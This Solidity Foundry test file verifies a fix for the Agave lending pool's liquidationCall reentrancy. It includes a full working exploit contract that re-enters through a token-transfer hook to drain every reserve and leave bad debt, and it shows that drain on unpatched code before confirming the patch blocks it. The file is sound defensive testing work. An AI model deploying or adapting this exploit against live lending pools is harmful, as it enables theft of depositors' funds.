// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch test for the Agave liquidationCall reentrancy (forge-only patch).
//
// The LendingPool 0x207E…0842 delegatecalls liquidationCall into the LendingPoolCollateralManager
// 0x85b7…ac61. The patch (patch/src/contracts/protocol/lendingpool/LendingPoolCollateralManager.sol,
// byte-identical to Agave's fix commit 31922797ba) moves the "collateral fully seized -> stop using it
// as collateral" flag write in front of the aToken burn/transfer that hands control to the liquidator.
// patch/build-runtime.py compiles it to patch/runtime/0x85b7….hex, which _applyPatch() etches.

interface IAgaveBridgedAsset is IERC20 {
    function mint(address, uint256) external returns (bool);
}

interface IAgavePoolUserConfig {
    function getUserConfiguration(address user) external view returns (uint256);
}

/// The attack from test/Agave_exp.sol, moved into a standalone contract so it can run against the
/// original and the patched collateral manager. Same numbers, same calls, same hook logic.
contract AgaveAttack {
    uint256 linkLendNum1 = 1.0000000000000002 ether;
    uint256 wethlendnum2 = 1;
    uint256 linkDebt3 = 0.7 ether;
    uint256 wethDebt4 = 1;
    uint256 linkWithdraw5 = 0.06666666666 ether;

    uint256 callCount = 0;
    uint256 wethLiqBeforeHack = 0;
    bool public withdrawAfterLiquidation = true;

    address aweth = 0xb5A165d9177555418796638447396377Edf4C18a;
    address gno = 0x9C58BAcC331c9aa871AFD802DB6379a98e80CEdb;
    address weth = 0x6A023CCd1ff6F2045C3309768eAd9E68F978f6e1;
    address link = 0xE2e73A1c69ecF83F464EFCE6A5be353a37cA09b2;
    address wbtc = 0x8e5bBbb09Ed1ebdE8674Cda39A0c169401db4252;
    address usdc = 0xDDAfbb505ad214D7b80b1f830fcCc89B60fb7A83;
    address wxdai = 0xe91D153E0b41518A2Ce8Dd3D7944Fa863463a97d;
    address[] assetAddrs;

    IAgaveBridgedAsset WETH = IAgaveBridgedAsset(weth);
    IAgaveBridgedAsset LINK = IAgaveBridgedAsset(link);
    ILendingPool lendingPool;

    uint256 public constant ethFlashloanAmt = 2728.934387414251504146 ether + 1;

    constructor(ILendingPool pool) {
        lendingPool = pool;
        assetAddrs = [usdc, gno, link, wbtc, wxdai];
        LINK.approve(address(lendingPool), type(uint256).max);
        WETH.approve(address(lendingPool), type(uint256).max);
    }

    function setWithdrawAfterLiquidation(bool v) external {
        withdrawAfterLiquidation = v;
    }

    // _initHF() of the PoC: a position that becomes liquidatable after 1 hour of interest.
    function prepare() external {
        wethLiqBeforeHack = _getAvailableLiquidity(weth);
        lendingPool.deposit(link, linkLendNum1, address(this), 0);
        lendingPool.deposit(weth, wethlendnum2, address(this), 0);
        lendingPool.setUserUseReserveAsCollateral(link, true);
        lendingPool.setUserUseReserveAsCollateral(weth, true);
        lendingPool.borrow(link, linkDebt3, 2, 0, address(this));
        lendingPool.borrow(weth, wethDebt4, 2, 0, address(this));
        lendingPool.withdraw(link, linkWithdraw5, address(this));
    }

    // _attackLogic() of the PoC (after the warp).
    function attack() external {
        lendingPool.liquidationCall(weth, weth, address(this), 2, false);
        if (!withdrawAfterLiquidation) return;
        lendingPool.withdraw(weth, IERC20(aweth).balanceOf(address(this)), address(this));
        WETH.transfer(address(1), ((ethFlashloanAmt * 1000) / 997) + 1);
    }

    function _getAvailableLiquidity(address asset) internal view returns (uint256) {
        DataTypesAave.ReserveData memory data = lendingPool.getReserveData(asset);
        return IERC20(asset).balanceOf(address(data.aTokenAddress));
    }

    function _borrow(address asset) internal {
        uint256 reserveTokenbal = _getAvailableLiquidity(asset);
        uint256 BorrowAmount = reserveTokenbal > 2 ? reserveTokenbal - 1 : 0;
        if (BorrowAmount > 0) lendingPool.borrow(asset, BorrowAmount, 2, 0, address(this));
    }

    function borrowTokens() internal {
        lendingPool.deposit(weth, WETH.balanceOf(address(this)) - 1, address(this), 0);
        for (uint256 i = 0; i < 5; i++) {
            _borrow(assetAddrs[i]);
        }
        lendingPool.borrow(weth, wethLiqBeforeHack, 2, 0, address(this));
    }

    function onTokenTransfer(address _from, uint256 _value, bytes memory) external {
        if (_from == aweth && _value == 1) {
            callCount++;
            if (callCount == 2) {
                borrowTokens();
            }
        }
    }
}

contract AgavePatchTest is Test {
    address constant COLLATERAL_MANAGER = 0x85b79018C781b499F2878BEe14E4e8B5DB31Ac61;
    string constant PATCHED_RUNTIME = "patch/runtime/0x85b79018c781b499f2878bee14e4e8b5db31ac61.hex";

    address constant provider = 0xA91B9095eFa6C0568467562032202108e49c9Ef8;
    address constant tokenOwner = 0xf6A78083ca3e2a662D6dd1703c939c8aCE2e268d;

    address constant aweth = 0xb5A165d9177555418796638447396377Edf4C18a;
    address constant gno = 0x9C58BAcC331c9aa871AFD802DB6379a98e80CEdb;
    address constant weth = 0x6A023CCd1ff6F2045C3309768eAd9E68F978f6e1;
    address constant link = 0xE2e73A1c69ecF83F464EFCE6A5be353a37cA09b2;
    address constant wbtc = 0x8e5bBbb09Ed1ebdE8674Cda39A0c169401db4252;
    address constant usdc = 0xDDAfbb505ad214D7b80b1f830fcCc89B60fb7A83;
    address constant wxdai = 0xe91D153E0b41518A2Ce8Dd3D7944Fa863463a97d;

    ILendingPool lendingPool;
    address[6] assets;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8553", 21_120_283);
        lendingPool = ILendingPool(ILendingPoolAddressesProvider(provider).getLendingPool());
        assets = [usdc, gno, link, wbtc, wxdai, weth];
    }

    function _applyPatch() internal {
        vm.etch(COLLATERAL_MANAGER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _liquidity(address asset) internal view returns (uint256) {
        return IERC20(asset).balanceOf(lendingPool.getReserveData(asset).aTokenAddress);
    }

    function _healthFactor(address user) internal view returns (uint256 hf) {
        (,,,,, hf) = lendingPool.getUserAccountData(user);
    }

    function _usesAsCollateral(address user, address asset) internal view returns (bool) {
        uint256 id = lendingPool.getReserveData(asset).id;
        uint256 cfg = IAgavePoolUserConfig(address(lendingPool)).getUserConfiguration(user);
        return (cfg >> (id * 2 + 1)) & 1 == 1;
    }

    /// Deploy the attacker, fund it like the PoC (bridge-owner mints), build the position and
    /// let one hour of interest make it liquidatable.
    function _preparedAttacker() internal returns (AgaveAttack a) {
        a = new AgaveAttack(lendingPool);
        vm.startPrank(tokenOwner);
        IAgaveBridgedAsset(weth).mint(address(a), a.ethFlashloanAmt());
        IAgaveBridgedAsset(link).mint(address(a), 1.0000000000000002 ether);
        vm.stopPrank();
        a.prepare();
        vm.warp(block.timestamp + 1 hours);
        vm.roll(block.number + 1);
        assertLt(_healthFactor(address(a)), 1e18, "position must be liquidatable");
    }

    // ---------------------------------------------------------------- control (original code)

    function test_vulnerable_reentrantLiquidationDrainsReserves() public {
        AgaveAttack a = _preparedAttacker();
        uint256 usdcLiq = _liquidity(usdc);
        a.attack();

        assertEq(IERC20(usdc).balanceOf(address(a)), usdcLiq - 1, "attacker took the USDC reserve");
        for (uint256 i = 0; i < 5; i++) {
            assertLe(_liquidity(assets[i]), 1, "reserve drained");
        }
        // The flash WETH came back out (collateral flag was cleared with a stale balance), so the
        // position is left deeply under water: bad debt for the pool.
        assertEq(IERC20(aweth).balanceOf(address(a)), 0, "deposited WETH withdrawn");
        assertLt(_healthFactor(address(a)), 1e15, "bad debt left behind");
        emit log_named_decimal_uint("USDC drained", IERC20(usdc).balanceOf(address(a)), 6);
        emit log_named_decimal_uint("WXDAI drained", IERC20(wxdai).balanceOf(address(a)), 18);
        emit log_named_decimal_uint("attacker health factor", _healthFactor(address(a)), 18);
    }

    // ---------------------------------------------------------------- patched

    function test_patched_exploitBlocked() public {
        _applyPatch();
        AgaveAttack a = _preparedAttacker();
        uint256[6] memory liqBefore;
        for (uint256 i = 0; i < 6; i++) liqBefore[i] = _liquidity(assets[i]);

        // Same attack: the hook still re-enters and borrows, but WETH stays flagged as collateral,
        // so pulling the deposited WETH back out runs GenericLogic.balanceDecreaseAllowed() (the
        // withdraw's health-factor check). Removing all of the collateral underflows its
        // liquidation-threshold arithmetic, and the whole attack reverts.
        vm.expectRevert(bytes("SafeMath: subtraction overflow"));
        a.attack();

        for (uint256 i = 0; i < 6; i++) {
            assertEq(_liquidity(assets[i]), liqBefore[i], "reserve liquidity unchanged");
        }
        assertEq(IERC20(usdc).balanceOf(address(a)), 0, "no USDC taken");
        assertEq(IERC20(gno).balanceOf(address(a)), 0, "no GNO taken");
        assertEq(IERC20(wbtc).balanceOf(address(a)), 0, "no WBTC taken");
        assertEq(IERC20(wxdai).balanceOf(address(a)), 0, "no WXDAI taken");
        emit log_named_decimal_uint("USDC reserve kept", liqBefore[0], 6);
        emit log_named_decimal_uint("WXDAI reserve kept", liqBefore[4], 18);
    }

    /// Root cause check: even if the attacker stops before the withdrawal and keeps the reentrant
    /// borrows, the deposit made inside the hook stays counted as collateral, so the position is
    /// not left under water (no bad debt) and the deposit cannot be taken back out.
    function test_patched_reentrantDepositStaysCollateral() public {
        _applyPatch();
        AgaveAttack a = _preparedAttacker();
        a.setWithdrawAfterLiquidation(false);
        a.attack();

        assertTrue(_usesAsCollateral(address(a), weth), "hook deposit still used as collateral");
        assertGe(_healthFactor(address(a)), 1e18, "position stays collateralized");
        uint256 awethBal = IERC20(aweth).balanceOf(address(a));
        assertGt(awethBal, 2700 ether, "WETH deposit is locked as collateral");
        // Taking the whole deposit back out (the PoC's last step) reverts in the health-factor check,
        // and so does taking half of it (VL_TRANSFER_NOT_ALLOWED = "6").
        vm.prank(address(a));
        vm.expectRevert(bytes("SafeMath: subtraction overflow"));
        lendingPool.withdraw(weth, awethBal, address(a));
        vm.prank(address(a));
        vm.expectRevert(bytes("6"));
        lendingPool.withdraw(weth, awethBal / 2, address(a));
        emit log_named_decimal_uint("attacker health factor", _healthFactor(address(a)), 18);
    }

    /// Honest liquidation of the same position by an EOA still works on the patched code: the
    /// debt is repaid, the liquidator gets the WETH collateral (plus bonus), and the fully seized
    /// WETH collateral is switched off for the borrower.
    function test_patched_honestLiquidationStillWorks() public {
        _applyPatch();
        AgaveAttack a = _preparedAttacker();
        address liquidator = makeAddr("liquidator");
        vm.prank(tokenOwner);
        IAgaveBridgedAsset(weth).mint(liquidator, 1 ether);

        uint256 collBefore = IERC20(aweth).balanceOf(address(a));
        assertGt(collBefore, 0);
        assertTrue(_usesAsCollateral(address(a), weth));
        address vDebt = lendingPool.getReserveData(weth).variableDebtTokenAddress;
        uint256 debtBefore = IERC20(vDebt).balanceOf(address(a));

        vm.startPrank(liquidator);
        IERC20(weth).approve(address(lendingPool), type(uint256).max);
        lendingPool.liquidationCall(weth, weth, address(a), 2, false);
        vm.stopPrank();

        assertEq(IERC20(aweth).balanceOf(address(a)), 0, "WETH collateral seized");
        assertEq(IERC20(weth).balanceOf(liquidator), 1 ether - 1 + collBefore, "liquidator paid 1 wei, got the collateral");
        assertEq(IERC20(vDebt).balanceOf(address(a)), debtBefore - 1, "1 wei of WETH debt repaid");
        assertFalse(_usesAsCollateral(address(a), weth), "fully seized collateral disabled");
        assertTrue(_usesAsCollateral(address(a), link), "LINK collateral untouched");
        emit log_named_uint("WETH collateral seized (wei)", collBefore);
        emit log_named_uint("WETH debt before (wei)", debtBefore);
    }
}
